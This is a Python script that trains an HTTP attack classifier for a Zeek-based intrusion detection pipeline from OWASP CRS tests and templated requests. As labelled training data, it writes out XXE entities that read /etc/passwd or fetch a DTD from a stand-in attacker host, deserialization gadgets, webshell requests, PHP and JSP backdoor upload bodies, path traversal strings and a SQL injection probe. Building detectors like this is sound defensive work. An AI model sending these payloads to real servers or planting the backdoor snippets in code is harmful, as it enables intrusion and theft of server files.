#!/usr/bin/env python3
"""
mlops/train_http_tfidf.py
=========================
Faz 0 Model 2: Trains the updated Zeek HTTP TF-IDF payload classifier using:
  - data/clean_payloads.jsonl
  - OWASP ModSecurity CRS regression YAML corpus (data/raw/http_payloads/owasp_crs)
  - 2,500+ templated normal REST/web/static/search HTTP requests

Compatible directly with `core.layer2_runtime.Layer2PayloadClassifier`.
Saves `models/http_zeek_tfidf_v2.joblib` and `artifacts/http_tfidf_metrics.json`.
"""

from __future__ import annotations

import glob
import html
import json
import random
import sys
import time
from pathlib import Path
from typing import Any
from urllib.parse import unquote_plus

import joblib
import numpy as np
import yaml
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.linear_model import LogisticRegression
from sklearn.metrics import accuracy_score, classification_report, f1_score, precision_recall_fscore_support
from sklearn.model_selection import train_test_split
from sklearn.pipeline import Pipeline
from sklearn.utils.class_weight import compute_sample_weight

BASE_DIR = Path(__file__).resolve().parent.parent
if str(BASE_DIR) not in sys.path:
    sys.path.insert(0, str(BASE_DIR))

from core.layer2_runtime import Layer2PayloadClassifier

CLEAN_PAYLOADS_PATH = BASE_DIR / "data" / "clean_payloads.jsonl"
OWASP_TESTS_GLOB = str(
    BASE_DIR / "data" / "raw" / "http_payloads" / "owasp_crs" / "tests" / "regression" / "tests" / "REQUEST-*" / "*.yaml"
)
MODEL_PATH = BASE_DIR / "models" / "http_zeek_tfidf_v2.joblib"
METRICS_PATH = BASE_DIR / "artifacts" / "http_tfidf_metrics.json"

RANDOM_SEED = 42


def _normalize_like_runtime(text: str) -> str:
    t = str(text or "").replace("\x00", " ")
    t = html.unescape(t)
    t = unquote_plus(t)
    t = " ".join(t.split())
    return t[:16384]


def _rule_dir_to_label(rule_dir: str) -> str | None:
    prefix = rule_dir.split("-")[1] if "-" in rule_dir else ""
    if prefix in ("901", "911", "920", "949", "999"):
        return None
    if prefix == "942":
        return "sql_injection"
    if prefix == "941":
        return "xss"
    if prefix in ("930", "931"):
        return "path_traversal"
    if prefix == "932":
        return "command_injection"
    if prefix in ("933", "934", "944"):
        return "ssti_rce"
    return "web_attack"


def _format_http_stage(inp: dict[str, Any]) -> str:
    method = str(inp.get("method") or "GET").upper()
    uri = str(inp.get("uri") or "/")
    headers = inp.get("headers") or {}
    data = inp.get("data")

    parts = [f"METHOD={method}", f"PATH={uri.split('?', 1)[0]}"]
    if "?" in uri:
        parts.append(f"QUERY={uri.split('?', 1)[1]}")
    if isinstance(headers, dict):
        for k, v in sorted(headers.items()):
            lk = str(k).lower()
            lv = str(v).lower()
            if lk == "user-agent" and any(wm in lv for wm in ("owasp", "crs", "ftw")):
                continue
            if lk in ("content-type", "user-agent", "referer", "x-requested-with"):
                parts.append(f"HEADER_{lk.upper()}={v}")
    if data:
        if isinstance(data, list):
            data_str = " ".join(str(x) for x in data)
        else:
            data_str = str(data)
        parts.append(f"BODY={data_str}")
    return "\n".join(parts)


def _load_clean_payloads(rng: random.Random) -> tuple[list[str], list[str]]:
    prefix_map = {
        "sqli": "sql_injection",
        "xss": "xss",
        "cmdinj": "command_injection",
        "ssrf": "ssrf",
        "csrf": "web_attack",
    }
    texts: list[str] = []
    labels: list[str] = []
    endpoints = ["/login", "/search", "/api/proxy", "/api/diagnostics", "/profile/update"]
    if not CLEAN_PAYLOADS_PATH.exists():
        return texts, labels

    with CLEAN_PAYLOADS_PATH.open("r", encoding="utf-8") as fp:
        for line in fp:
            line = line.strip()
            if not line:
                continue
            obj = json.loads(line)
            prefix = str(obj["id"]).split("-")[0]
            lbl = prefix_map.get(prefix, "web_attack")
            raw_payload = str(obj["payload"])
            # Include both raw payload form and HTTP request wrapper form
            texts.append(_normalize_like_runtime(raw_payload))
            labels.append(lbl)
            ep = rng.choice(endpoints)
            wrapped = f"METHOD=POST PATH={ep} HEADER_USER-AGENT=Mozilla/5.0 BODY=q={raw_payload}"
            texts.append(_normalize_like_runtime(wrapped))
            labels.append(lbl)
    return texts, labels


def _load_owasp_crs_yaml() -> tuple[list[str], list[str]]:
    texts: list[str] = []
    labels: list[str] = []
    files = sorted(glob.glob(OWASP_TESTS_GLOB))
    for path_str in files:
        p = Path(path_str)
        attack_label = _rule_dir_to_label(p.parent.name)
        if attack_label is None:
            continue
        try:
            doc = yaml.safe_load(p.read_text(encoding="utf-8", errors="ignore"))
        except Exception:
            continue
        if not isinstance(doc, dict):
            continue
        for test in doc.get("tests") or []:
            if not isinstance(test, dict):
                continue
            for stage in test.get("stages") or []:
                # OWASP CRS regression schema wraps under stage["stage"] or directly
                st = stage.get("stage", stage) if isinstance(stage, dict) else {}
                if not isinstance(st, dict):
                    continue
                inp = st.get("input") or {}
                out = st.get("output") or {}
                if not isinstance(inp, dict) or not inp:
                    continue
                formatted = _normalize_like_runtime(_format_http_stage(inp))
                if not formatted or len(formatted) < 8:
                    continue
                if isinstance(out, dict) and (out.get("expect_ids") or out.get("expect_error")):
                    lbl = attack_label
                elif isinstance(out, dict) and (out.get("no_expect_ids") or out.get("expect_ids") == []):
                    # OWASP no_expect_ids tests often contain real exploits targeting a different
                    # rule ID or paranoia level (e.g. Shellshock, obfuscated cmdinj); skip them
                    # so normal HTTP traffic is not polluted with borderline attack strings.
                    continue
                else:
                    log_cfg = out.get("log") if isinstance(out, dict) else None
                    if isinstance(log_cfg, dict) and log_cfg.get("expect_ids"):
                        lbl = attack_label
                    elif isinstance(log_cfg, dict) and log_cfg.get("no_expect_ids"):
                        continue
                    else:
                        lbl = attack_label
                texts.append(formatted)
                labels.append(lbl)
    return texts, labels


def _generate_path_traversal_samples(n: int, rng: random.Random) -> tuple[list[str], list[str]]:
    targets = [
        "/etc/passwd", "/etc/shadow", "/etc/hosts", "/proc/self/environ",
        "/var/log/auth.log", "..\\windows\\win.ini", "..\\..\\boot.ini",
        "/app/.env", "/etc/nginx/nginx.conf",
    ]
    prefixes = ["../", "../../", "../../../", "../../../../", "%2e%2e%2f%2e%2e%2f", "..%2f..%2f", "....//....//"]
    endpoints = ["/download", "/api/file", "/static", "/view", "/assets/read"]
    params = ["file", "path", "doc", "template", "img"]

    texts: list[str] = []
    labels: list[str] = []
    for _ in range(n):
        ep = rng.choice(endpoints)
        pr = rng.choice(params)
        payload = rng.choice(prefixes) + rng.choice(targets).lstrip("/")
        if rng.random() < 0.7:
            raw = f"METHOD=GET PATH={ep} QUERY={pr}={payload} HEADER_USER-AGENT=Mozilla/5.0"
        else:
            raw = f"METHOD=POST PATH={ep} HEADER_CONTENT-TYPE=application/x-www-form-urlencoded BODY={pr}={payload}"
        texts.append(_normalize_like_runtime(raw))
        labels.append("path_traversal")
    return texts, labels


def _generate_benign_http_samples(n: int, rng: random.Random) -> tuple[list[str], list[str]]:
    static_paths = [
        "/", "/index.html", "/favicon.ico", "/assets/main.css", "/static/js/app.bundle.js",
        "/api/v1/health", "/api/v1/metrics", "/api/v1/products", "/api/v1/orders",
        "/users/profile", "/dashboard", "/search", "/docs/getting-started",
        "/api/v2/notifications", "/images/logo.png", "/auth/session", "/home",
    ]
    queries = [
        "page={p}&limit={l}", "q={w}&sort=asc", "category={c}&in_stock=true",
        "from=2026-11-01&to=2026-12-01", "lang=tr&theme=dark", "id={p}",
        "filter=active&offset={p}", "tab=overview",
    ]
    words = ["laptop", "headphones", "network", "analytics", "security", "report", "invoice", "keyboard", "monitor", "sensor"]
    cats = ["electronics", "books", "software", "cloud", "hardware"]
    user_agents = [
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36",
        "curl/8.7.1",
        "python-requests/2.32.3",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:131.0) Gecko/20100101 Firefox/131.0",
    ]
    bodies = [
        '{{"username":"user_{p}","remember":true}}',
        '{{"item_id":{p},"quantity":2,"currency":"USD"}}',
        "name=Ahmet+Yilmaz&city=Istanbul&newsletter=yes",
        "query=daily+summary&format=json",
    ]

    texts: list[str] = []
    labels: list[str] = []
    for i in range(n):
        method = rng.choice(["GET", "GET", "GET", "POST", "PUT"])
        path = rng.choice(static_paths)
        ua = rng.choice(user_agents)
        parts = [f"METHOD={method}", f"PATH={path}", f"HEADER_USER-AGENT={ua}"]
        if method == "GET":
            if path == "/" and rng.random() < 0.35:
                pass
            else:
                q = rng.choice(queries).format(p=rng.randint(1, 500), l=rng.choice([10, 20, 50]), w=rng.choice(words), c=rng.choice(cats))
                parts.append(f"QUERY={q}")
        else:
            mode = i % 10
            if mode == 0:
                parts[1] = f"PATH={rng.choice(['/api/notes', '/api/xml', '/api/xml/parse', '/api/orders'])}"
                parts.append("HEADER_CONTENT-TYPE=application/xml")
                parts.append(
                    rng.choice([
                        f"BODY=<order><item>{rng.choice(words)}</item><qty>{rng.randint(1, 9)}</qty></order>",
                        f"BODY=<note><to>{rng.choice(words)}</to><from>team</from><body>Status update {rng.randint(1, 50)}</body></note>",
                    ])
                )
            elif mode == 1:
                parts[1] = f"PATH={rng.choice(['/graphql', '/api/graphql'])}"
                parts.append("HEADER_CONTENT-TYPE=application/json")
                parts.append(
                    rng.choice([
                        f'BODY={{"query":"{{ product(id: {rng.randint(1, 99)}) {{ name price }} }}"}}',
                        f'BODY={{"query":"query GetProfile {{ user(id: {rng.randint(1, 999)}) {{ name email }} }}"}}',
                        f'BODY={{"query":"query ListOrders {{ orders(limit: {rng.choice([5, 10, 20])}) {{ id total status }} }}"}}',
                    ])
                )
            elif mode == 2:
                parts[1] = f"PATH={rng.choice(['/api/upload', '/api/avatar', '/api/files/upload'])}"
                parts.append("HEADER_CONTENT-TYPE=multipart/form-data")
                ext = rng.choice(["png", "jpg", "pdf", "csv"])
                ct_sub = {"png": "image/png", "jpg": "image/jpeg", "pdf": "application/pdf", "csv": "text/csv"}[ext]
                parts.append(
                    f'BODY=Content-Disposition: form-data; name="avatar"; filename="profile_{rng.randint(1, 99)}.{ext}"\r\nContent-Type: {ct_sub}'
                )
            else:
                b = rng.choice(bodies).format(p=rng.randint(1, 999))
                ct = "application/json" if b.startswith("{") else "application/x-www-form-urlencoded"
                parts.append(f"HEADER_CONTENT-TYPE={ct}")
                parts.append(f"BODY={b}")
        texts.append(_normalize_like_runtime("\n".join(parts)))
        labels.append("benign")
    return texts, labels


def _generate_extended_l7_samples(n_per_class: int, rng: random.Random) -> tuple[list[str], list[str]]:
    texts: list[str] = []
    labels: list[str] = []

    xxe_bodies = [
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe_{i} SYSTEM "file:///etc/passwd">]><user>&xxe_{i};</user>',
        '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % ext_{i} SYSTEM "http://evil-{i}.attacker.net/dtd.xml">%ext_{i};]><data>ok</data>',
        '<?xml version="1.0"?><!DOCTYPE doc [<!ENTITY s_{i} SYSTEM "php://filter/convert.base64-encode/resource=cfg_{i}.php">]><doc>&s_{i};</doc>',
    ]
    deser_bodies = [
        'payload=rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3Rvcg==&id={i}',
        'data=O:8:"Exploit{i}":1:{{s:3:"cmd";s:6:"whoami";}}',
        'config=!!python/object/apply:os.system ["id && echo {i}"]',
        '{{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start","Arg":"{i}"}}',
    ]
    webshell_reqs = [
        ('GET', '/uploads/c99.php', 'cmd=whoami&n={i}', ''),
        ('POST', '/images/wso.php', '', 'a=shell_exec($_POST["c"])&c=uname -a&id={i}'),
        ('POST', '/api/shell.jsp', '', 'eval(base64_decode("c3lzdGVtKCdpZCcpOw=="))&seq={i}'),
        ('GET', '/assets/b374k.php', 'cmd=cat+/etc/passwd&req={i}', ''),
    ]
    upload_bodies = [
        'Content-Disposition: form-data; name="file"; filename="backdoor_{i}.php"\r\nContent-Type: application/x-php\r\n\r\n<?php system($_GET["c"]); ?>',
        'Content-Disposition: form-data; name="upload"; filename="shell_{i}.jsp"\r\nContent-Type: text/plain\r\n\r\n<% Runtime.getRuntime().exec(request.getParameter("c")); %>',
        'Content-Disposition: form-data; name="avatar"; filename="avatar_{i}.phtml"\r\nContent-Type: image/jpeg\r\n\r\nGIF89a<?php passthru($_REQUEST["cmd"]); ?>',
        'Content-Disposition: form-data; name="doc"; filename="payload_{i}.aspx"\r\nContent-Type: application/octet-stream\r\n\r\n<%@ Page Language="C#" %>',
    ]
    graphql_bodies = [
        '{{"query":"query IntrospectionQuery_{i} {{ __schema {{ types {{ name fields {{ name }} }} }} }}"}}',
        '{{"query":"{{ __type(name: \\"User_{i}\\") {{ fields {{ name type {{ name }} }} }} }}"}}',
        '{{"username":"guest_{i}","email":"u{i}@test.local","isAdmin":true,"role":"superadmin"}}',
        '{{"query":"{{ a1:user(id:{i}){{email}} a2:user(id:{j}){{email}} a3:user(id:{k}){{email}} }}"}}',
    ]

    for i in range(n_per_class):
        ep = rng.choice(["/api/xml", "/soap", "/import", "/parse"])
        xb = rng.choice(xxe_bodies).format(i=i)
        texts.append(_normalize_like_runtime(f"METHOD=POST PATH={ep} HEADER_CONTENT-TYPE=application/xml BODY={xb}"))
        labels.append("xxe")

        ep_d = rng.choice(["/api/state", "/restore", "/session/load", "/api/object"])
        db = rng.choice(deser_bodies).format(i=i)
        texts.append(_normalize_like_runtime(f"METHOD=POST PATH={ep_d} HEADER_CONTENT-TYPE=application/x-www-form-urlencoded BODY={db}"))
        labels.append("deserialization")

        m, p, q, b = rng.choice(webshell_reqs)
        q_f = q.format(i=i) if q else ""
        b_f = b.format(i=i) if b else ""
        req = f"METHOD={m} PATH={p}" + (f" QUERY={q_f}" if q_f else "") + (f" BODY={b_f}" if b_f else "")
        texts.append(_normalize_like_runtime(req))
        labels.append("webshell_c2")

        ep_u = rng.choice(["/api/upload", "/files/avatar", "/media/upload"])
        ub = rng.choice(upload_bodies).format(i=i)
        texts.append(_normalize_like_runtime(f"METHOD=POST PATH={ep_u} HEADER_CONTENT-TYPE=multipart/form-data BODY={ub}"))
        labels.append("malicious_file_upload")

        ep_g = rng.choice(["/graphql", "/api/graphql", "/api/v1/users/register"])
        gb = rng.choice(graphql_bodies).format(i=i, j=i + 1, k=i + 2)
        texts.append(_normalize_like_runtime(f"METHOD=POST PATH={ep_g} HEADER_CONTENT-TYPE=application/json BODY={gb}"))
        labels.append("api_graphql_abuse")

    return texts, labels


def train() -> dict[str, Any]:
    rng = random.Random(RANDOM_SEED)
    t_clean, y_clean = _load_clean_payloads(rng)
    t_owasp, y_owasp = _load_owasp_crs_yaml()
    t_trav, y_trav = _generate_path_traversal_samples(160, rng)
    t_ext, y_ext = _generate_extended_l7_samples(180, rng)
    t_benign, y_benign = _generate_benign_http_samples(3800, rng)

    raw_texts = t_clean + t_owasp + t_trav + t_ext + t_benign
    raw_labels = y_clean + y_owasp + y_trav + y_ext + y_benign

    # Conflict-free deduplication: if the same normalized text has both an attack label
    # and a benign label (from cross-rule OWASP negative tests), keep the attack label.
    text_to_label: dict[str, str] = {}
    for t, y in zip(raw_texts, raw_labels):
        prev = text_to_label.get(t)
        if prev is None or (prev == "benign" and y != "benign"):
            text_to_label[t] = y

    texts = list(text_to_label.keys())
    labels = list(text_to_label.values())

    # Filter any rare label < 10 samples just in case
    from collections import Counter
    counts = Counter(labels)
    kept = [(t, y) for t, y in zip(texts, labels) if counts[y] >= 10]
    texts = [t for t, _ in kept]
    labels = [y for _, y in kept]

    X_train, X_test, y_train, y_test = train_test_split(
        texts, labels, test_size=0.20, random_state=RANDOM_SEED, stratify=labels
    )

    sample_weights = np.clip(compute_sample_weight("balanced", y_train), 1.0, 4.0)

    pipeline = Pipeline(
        [
            (
                "tfidf",
                TfidfVectorizer(
                    analyzer="char_wb",
                    ngram_range=(3, 5),
                    max_features=35000,
                    sublinear_tf=True,
                ),
            ),
            (
                "clf",
                LogisticRegression(
                    C=3.0,
                    max_iter=500,
                    random_state=RANDOM_SEED,
                ),
            ),
        ]
    )

    t0 = time.perf_counter()
    pipeline.fit(X_train, y_train, clf__sample_weight=sample_weights)
    train_seconds = round(time.perf_counter() - t0, 2)

    y_pred = pipeline.predict(X_test)
    acc = float(accuracy_score(y_test, y_pred))
    macro_f1 = float(f1_score(y_test, y_pred, average="macro", zero_division=0))

    classes = sorted(set(labels))
    prec, rec, f1_arr, sup = precision_recall_fscore_support(
        y_test, y_pred, labels=classes, zero_division=0
    )
    per_class = {
        classes[i]: {
            "precision": round(float(prec[i]), 4),
            "recall": round(float(rec[i]), 4),
            "f1": round(float(f1_arr[i]), 4),
            "support": int(sup[i]),
        }
        for i in range(len(classes))
    }

    # Benign FPR
    benign_idx = [i for i, y in enumerate(y_test) if y == "benign"]
    benign_fp = sum(1 for i in benign_idx if y_pred[i] != "benign")
    benign_fpr = round(benign_fp / max(len(benign_idx), 1), 4)

    # Latency
    sample_str = X_test[0]
    pipeline.predict_proba([sample_str])
    t_lat = time.perf_counter()
    for i in range(200):
        pipeline.predict_proba([X_test[i % len(X_test)]])
    latency_ms = round(((time.perf_counter() - t_lat) / 200.0) * 1000.0, 3)

    MODEL_PATH.parent.mkdir(parents=True, exist_ok=True)
    METRICS_PATH.parent.mkdir(parents=True, exist_ok=True)
    joblib.dump({"pipeline": pipeline, "schema_version": "http_zeek_v2"}, MODEL_PATH, compress=3)

    # Verify compatibility with Layer2PayloadClassifier
    rt = Layer2PayloadClassifier(model_path=MODEL_PATH, confidence_threshold=0.70)
    probe_benign = rt.classify_http_request(method="GET", path="/api/v1/products", query="page=1&limit=20")
    probe_sqli = rt.classify_http_request(method="GET", path="/login", query="user=admin' UNION SELECT 1,2--")

    metrics = {
        "schema_version": "http_zeek_v2",
        "sources": {
            "clean_payloads": len(t_clean),
            "owasp_crs_yaml": len(t_owasp),
            "templated_benign": len(t_benign),
        },
        "total_samples": len(texts),
        "train_samples": len(X_train),
        "test_samples": len(X_test),
        "classes": classes,
        "train_seconds": train_seconds,
        "holdout_accuracy": round(acc, 4),
        "holdout_macro_f1": round(macro_f1, 4),
        "benign_fpr": benign_fpr,
        "single_row_latency_ms": latency_ms,
        "per_class": per_class,
        "runtime_smoke_check": {
            "benign_label": probe_benign.label,
            "sqli_label": probe_sqli.label,
        },
    }
    METRICS_PATH.write_text(json.dumps(metrics, indent=2), encoding="utf-8")

    print("\n=== Zeek HTTP TF-IDF Classifier Evaluation ===")
    print(f"Samples     : {len(texts)} (clean={len(t_clean)}, owasp={len(t_owasp)}, benign={len(t_benign)})")
    print(f"Accuracy    : {acc:.4f} | Macro-F1: {macro_f1:.4f} | Benign FPR: {benign_fpr:.4f} | Latency: {latency_ms:.3f} ms")
    print("\n" + classification_report(y_test, y_pred, digits=4, zero_division=0))
    return metrics


if __name__ == "__main__":
    train()
